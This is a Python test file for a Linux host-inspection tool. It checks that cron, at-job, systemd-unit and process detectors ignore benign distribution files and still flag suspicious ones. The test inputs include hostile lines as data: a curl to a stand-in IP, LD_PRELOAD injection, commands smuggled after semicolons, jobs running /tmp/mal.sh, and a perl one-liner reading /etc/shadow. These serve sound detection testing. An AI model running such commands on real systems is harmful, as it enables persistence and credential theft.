# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-only
# ==============================================================================
# FILE: tests/test_alarme_falso_em_host_limpo.py
# DESCRIPTION: [F-501] Findings that clean Debian, Ubuntu, Fedora and AlmaLinux
#              hosts produced in the lab on 2026-12-22, each one next to the case
#              that must stay a finding; and the renamed utility that a host with
#              many programs of the same size hid.
# AUTHOR: Mario Luz (Sys-Inspector Project)
# ==============================================================================

import os
import shutil
import time

import pytest

from src.collectors import memory_forensics as mf
from src.collectors import persistence as P
from src.collectors.process_security import collect_process_security
from src.detections import utilitario_renomeado
from src.detections import Contexto


@pytest.fixture(autouse=True)
def _data_do_inode(monkeypatch):
    """The files of these tests have just been created: only the date of the content is old."""
    monkeypatch.setattr(P, "_mudou_com_data_antiga", lambda meta: False)


COMENTARIO = "# DO NOT EDIT OR REMOVE\n# This file is a simple placeholder\n\n"


def _cron(monkeypatch, tmp_path, texto, nome=".placeholder"):
    """Findings of a cron folder with a single file."""
    arquivo = tmp_path / nome
    arquivo.write_text(texto)
    antigo = time.time() - 10 * 86400
    os.utime(str(arquivo), (antigo, antigo))
    isdir, listdir = os.path.isdir, os.listdir
    monkeypatch.setattr(P.os.path, "isdir", lambda p: p == "/etc/cron.d")
    monkeypatch.setattr(P.os, "listdir", lambda p: [str(arquivo)] if p == "/etc/cron.d" else [])
    monkeypatch.setattr(P.os.path, "isfile", lambda p: p == str(arquivo))
    try:
        return [f for f in P._collect_cron() if f.target == str(arquivo)]
    finally:
        monkeypatch.setattr(P.os.path, "isdir", isdir)
        monkeypatch.setattr(P.os, "listdir", listdir)


def test_placeholder_so_com_comentarios_nao_e_achado(monkeypatch, tmp_path):
    assert _cron(monkeypatch, tmp_path, COMENTARIO) == []


@pytest.mark.parametrize("texto", [
    COMENTARIO + "* * * * * root /usr/bin/id\n",
    COMENTARIO + "# x\n" * P.MAX_ANALISE + "* * * * * root /usr/bin/id\n",      # past what is read
    ""])
def test_arquivo_oculto_com_conteudo_continua_alto(monkeypatch, tmp_path, texto):
    achados = _cron(monkeypatch, tmp_path, texto)
    assert [f.severity for f in achados] == ["High"]


# As at(1) writes it on Fedora 45, measured on 2026-12-22.
TAREFA = ("#!/bin/sh\n# atrun uid=1000 gid=1000\n# mail ana 0\numask 22\n"
          "SENHA_X=a\\ b\\$c\\;d; export SENHA_X\nNL=/tmp/l1\"\n\"/tmp/l2; export NL\n"
          "PATH=/home/ana/bin:/usr/bin; export PATH\ncd /tmp/obra\\ 1 || {\n"
          "\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\n"
          "${SHELL:-/bin/sh} << 'marcinDELIMITER1'\n%s\nmarcinDELIMITER1\n")


def _at(monkeypatch, tmp_path, texto, nome="a0000101c93ff0", dias=10, modo=0o600):
    arquivo = tmp_path / nome
    arquivo.write_text(texto)
    arquivo.chmod(modo)
    quando = time.time() - dias * 86400
    os.utime(str(arquivo), (quando, quando))
    monkeypatch.setattr(P, "PASTAS_DO_AT", (str(tmp_path),))
    return [f for f in P._collect_cron() if f.target == str(arquivo)]


@pytest.mark.parametrize("texto, modo, gravidade", [
    ("", 0o600, None), ("0000a\n", 0o600, None),
    ("0000a\n", 0o666, "High"), ("/usr/bin/id\n", 0o600, "High")])
def test_contador_do_at_nao_e_tarefa(monkeypatch, tmp_path, texto, modo, gravidade):
    """[F-502] FAILS on 2.0.3: the .SEQ of openSUSE and SLES, a counter, showed as High."""
    achados = _at(monkeypatch, tmp_path, texto, ".SEQ", modo=modo)
    assert [f.severity for f in achados] == ([gravidade] if gravidade else [])


def test_as_filas_do_at_de_cada_distribuicao_sao_lidas():
    assert set(P.PASTAS_DO_AT) == {"/var/spool/atjobs", "/var/spool/at", "/var/spool/cron/atjobs"}


def test_ambiente_e_pasta_de_quem_agendou_nao_sao_execucao(monkeypatch, tmp_path):
    assert _at(monkeypatch, tmp_path, TAREFA % "/usr/bin/true") == []
    recente, = _at(monkeypatch, tmp_path, TAREFA % "/usr/bin/true", dias=0)
    assert recente.severity == "Medium" and "/usr/bin/true" in recente.evidence["content"]
    assert "SENHA_X" not in recente.evidence["content"]


@pytest.mark.parametrize("texto", [
    TAREFA % "/tmp/mal.sh",
    "LD_PRELOAD=/tmp/mal.so; export LD_PRELOAD\n" + TAREFA % "/usr/bin/true",
    (TAREFA % "/usr/bin/true").replace("PATH=", "PATH=/tmp:"),
    "X=$(/tmp/mal.sh); export X\n" + TAREFA % "/usr/bin/true",
    "X=1; /tmp/mal.sh; export X\n" + TAREFA % "/usr/bin/true",
    TAREFA.replace("cd /tmp/obra\\ 1", "cd /tmp/a; /tmp/mal.sh") % "/usr/bin/true"])
def test_tarefa_do_at_que_executa_de_pasta_temporaria_e_critica(monkeypatch, tmp_path, texto):
    assert [f.severity for f in _at(monkeypatch, tmp_path, texto)] == ["Critical"]


NETPLAN = "/run/systemd/system/netplan-ovs-cleanup.service"
UNIDADE = ("[Unit]\nDescription=OpenVSwitch configuration for cleanup\nDefaultDependencies=no\n"
           "Wants=ovsdb-server.service\nAfter=ovsdb-server.service\n"
           "ConditionFileIsExecutable=/usr/bin/ovs-vsctl\nBefore=network.target\nWants=network.target\n\n"
           "[Service]\nType=oneshot\nTimeoutStartSec=10s\nStartLimitBurst=0\n"
           "ExecStart=/usr/sbin/netplan apply --only-ovs-cleanup\n")


# [F-825] What netplan 1.x writes on Ubuntu 24.04 at each boot.
AJUSTE = "/run/systemd/system/systemd-networkd-wait-online.service.d/10-netplan.conf"
ESPERA = ("[Unit]\nConditionPathIsSymbolicLink=/run/systemd/generator/network-online.target.wants/"
          "systemd-networkd-wait-online.service\n\n[Service]\nExecStart=\n"
          "ExecStart=/lib/systemd/systemd-networkd-wait-online -i enp0s3:degraded\n"
          "ExecStart=/lib/systemd/systemd-networkd-wait-online --any -o routable -i enp0s3\n")


@pytest.mark.parametrize("path, texto, dono, gravidade", [
    (AJUSTE, ESPERA, "systemd", None),
    (AJUSTE, ESPERA.replace("=/lib", "=/usr/lib"), "systemd", None),
    (AJUSTE, ESPERA, None, "Medium"),
    (AJUSTE, ESPERA + "ExecStartPost=/usr/bin/curl http://192.0.2.1/x\n", "systemd", "Medium"),
    (AJUSTE, ESPERA + "Environment=LD_PRELOAD=/usr/lib/x.so\n", "systemd", "Medium"),
    (AJUSTE, ESPERA + "ExecStart=/usr/bin/curl http://192.0.2.1/x\n", "systemd", "Medium"),
    (AJUSTE, ESPERA + "ExecStart=/lib/systemd/systemd-networkd-wait-online-x\n", "systemd", "Medium"),
    (AJUSTE, ESPERA + "#" * P.MAX_ANALISE, "systemd", "Medium"),
    (AJUSTE.replace("10-", "20-"), ESPERA, "systemd", "Medium"),
    (AJUSTE.replace("/run/", "/etc/"), ESPERA, "systemd", "Medium"),
    (AJUSTE.replace("networkd-wait-online", "resolved"), ESPERA, "systemd", "Medium"),
    # [F-826] A second command in the line, and settings that change which program runs.
    (AJUSTE, ESPERA.replace("degraded\n", "degraded ; /usr/bin/xmal\n"), "systemd", "Medium"),
    (AJUSTE, ESPERA.replace("-i enp0s3\n", "-i %n\n"), "systemd", "Medium"),
    (AJUSTE, ESPERA.replace("-i enp0s3\n", "-i enp0s3 --x=/y\n"), "systemd", "Medium"),
    (NETPLAN, UNIDADE.replace("cleanup\n", "cleanup ; /usr/bin/xmal\n"), "netplan.io", "Medium"),
    (NETPLAN, UNIDADE.replace("apply --only-ovs-cleanup", "generate --root-dir /opt/x"), "netplan.io", "Medium"),
    (NETPLAN.replace("ovs-cleanup", "x"), UNIDADE, "netplan.io", "Medium")] + [
    (p, t + linha + "\n", "pacote", "Medium") for p, t in ((AJUSTE, ESPERA), (NETPLAN, UNIDADE)) for linha in (
        "BindPaths=/opt/x:/usr/sbin/netplan", "BindReadOnlyPaths=/opt/x:/usr", "RootDirectory=/opt/x",
        "RootImage=/opt/x.img", "PassEnvironment=LD_PRELOAD", "OnSuccess=x.service", "Wants=x.service",
        "Requires=x.service", "ExecStart=!/usr/sbin/netplan apply --only-ovs-cleanup")] + [
    (AJUSTE, ESPERA + "# \0Wants=x.service\n", "systemd", "High"),
    (NETPLAN, UNIDADE + "After=\0Wants=x.service\n", "netplan.io", "High"),
    (NETPLAN, UNIDADE, "netplan.io", None),
    (NETPLAN, UNIDADE + "Environment=LD_PRELOAD=/usr/lib/x.so\n", "netplan.io", "Medium"),
    (NETPLAN, UNIDADE + "ExecStartPost=/usr/bin/curl http://192.0.2.1/x\n", "netplan.io", "Medium"),
    (NETPLAN, UNIDADE.replace("cleanup\n", "\\\n x\n"), "netplan.io", "Medium"),
    (NETPLAN, UNIDADE.replace("cleanup\n", "\\\r\n x\r\n"), "netplan.io", "Medium"),
    (NETPLAN, UNIDADE + "#" * P.MAX_ANALISE + "\nExecStartPost=/usr/bin/curl http://192.0.2.1/x\n",
     "netplan.io", "Medium"),
    # Invalid bytes grow when encoded back: comparing sizes would hide the cut.
    (NETPLAN, UNIDADE + "#" + "\ufffd" * P.MAX_ANALISE, "netplan.io", "Medium"),
    (NETPLAN, "[Service]\n", "netplan.io", "Medium"),
    (NETPLAN, UNIDADE, None, "Medium"),
    ("/etc/systemd/system/netplan-x.service", UNIDADE, "netplan.io", "Medium"),
    ("/run/systemd/system/outra.service", UNIDADE, "netplan.io", "Medium")])
def test_unidade_que_o_netplan_reescreve(monkeypatch, path, texto, dono, gravidade):
    from src.collectors import integrity
    monkeypatch.setattr(P, "_iter_user_homes", lambda: [])
    monkeypatch.setattr(integrity, "package_owner", lambda p: dono)
    monkeypatch.setattr(P.os.path, "isdir", lambda p: path.startswith(p + "/"))
    monkeypatch.setattr(P.glob, "glob", lambda p: (
        [path] if p in (os.path.dirname(path) + "/*.service",
                        os.path.dirname(os.path.dirname(path)) + "/*service.d/*.conf") else []))
    monkeypatch.setattr(P, "_stat_info", lambda p: {"path": p, "mtime": time.time() - 60})
    monkeypatch.setattr(P, "_read_text", lambda p: texto[:P.MAX_ANALISE])
    achados = [f.severity for f in P._collect_systemd_units() if f.target == path]
    assert achados == ([gravidade] if gravidade else [])


@pytest.mark.parametrize("exe, cmd, gravidade", [
    ("/usr/bin/perl", "/usr/sbin/dpkg-preconfigure --apt", "Low"),
    ("/usr/bin/perl", "/usr/bin/perl -w /usr/share/debconf/frontend /x", "Low"),
    ("/usr/bin/perl", "perl -e open(F,'/etc/shadow') /usr/share/debconf/frontend", "High"),
    ("/usr/bin/perl", "/usr/bin/perl /usr/bin/local-script", "High"),
    ("/usr/bin/perl", "/usr/bin/perl /tmp/x.pl", "High"),
    ("/tmp/perl", "/usr/share/debconf/frontend", "High"),
    ("/usr/bin/python3", "/usr/share/debconf/frontend", "High")])
def test_script_perl_de_pacote_que_consulta_contas(monkeypatch, exe, cmd, gravidade):
    from src.collectors import integrity
    monkeypatch.setattr(integrity, "package_owner", lambda p: None if "local" in p else "pacote")
    proc = {"cmd": cmd, "exe_path": exe, "uid": 0, "open_files": ["/etc/shadow"]}
    achados = [f for f in collect_process_security({"7": proc}) if f.category == "credentials"]
    assert [f.severity for f in achados] == [gravidade]


def test_cron_cortado_com_bytes_invalidos_continua_alto(monkeypatch, tmp_path):
    """[AUD-250] 4000 invalid bytes read as 4000 characters weigh 12000 when encoded back."""
    arquivo = tmp_path / ".x"
    monkeypatch.setattr(P, "MAX_ANALISE", 8192)
    arquivo.write_bytes(b"#" + b"\xff" * 4000 + b"\n" + b"#\n" * 3000 + b"* * * * * root /usr/bin/id\n")
    texto = P._read_text(str(arquivo), P.MAX_ANALISE)
    assert "/usr/bin/id" not in texto and not P._so_comentarios(texto)


def test_cache_de_bibliotecas_trocado_nao_e_biblioteca(monkeypatch):
    def mapa(perms, caminho):
        return {"start": "1", "end": "2", "perms": perms, "inode": 5, "path": caminho, "size": 1}
    monkeypatch.setattr(mf, "_ler_mapas", lambda pid: [
        mapa("r--p", "/etc/ld.so.cache (deleted)"),
        mapa("r--p", "/home/x/mal.so (deleted)"), mapa("r-xp", "/home/x/mal.so (deleted)")])
    achadas = mf.find_foreign_libraries(42)
    assert [(a["path"], a.get("missing")) for a in achadas] == [("/home/x/mal.so (deleted)", True)]


def test_auxiliar_do_userdbd_pode_ler_o_shadow():
    def achados(exe):
        proc = {"cmd": "systemd-userwor", "exe_path": exe, "uid": 0, "open_files": ["/etc/shadow"]}
        return [f for f in collect_process_security({"791": proc}) if f.category == "credentials"]
    assert achados("/usr/lib/systemd/systemd-userwork") == []
    assert len(achados("/tmp/systemd-userwork")) == 1


def test_utilitario_renomeado_entre_muitos_do_mesmo_tamanho(tmp_path, monkeypatch):
    """FAILS on 2.0.3 when the original is not among the first eight of its size."""
    raiz = str(tmp_path)
    os.makedirs(os.path.join(raiz, "usr/bin"))
    os.makedirs(os.path.join(raiz, "tmp/c"))
    nomes = ["prog%02d" % n for n in range(20)]
    for nome in nomes:
        with open(os.path.join(raiz, "usr/bin", nome), "wb") as arq:
            arq.write(b"\x7fELF" + nome.encode("ascii") * 50)
    listdir = os.listdir
    monkeypatch.setattr(utilitario_renomeado.os, "listdir", lambda p: sorted(listdir(p)))
    shutil.copy(os.path.join(raiz, "usr/bin/prog19"), os.path.join(raiz, "tmp/c/outro"))
    procs = {"50": {"name": "outro", "exe_path": "/tmp/c/outro", "ppid": 1}}
    contexto = Contexto(processos=procs, raiz=raiz)
    assert [f.evidence["original"] for f in utilitario_renomeado.detectar(contexto)] == ["/usr/bin/prog19"]
    # The cost stays bounded: past the time limit no other file is read, and the outcome says so.
    monkeypatch.setattr(utilitario_renomeado, "TETO_S", -1.0)
    assert utilitario_renomeado.detectar(contexto) == [] and contexto.limites
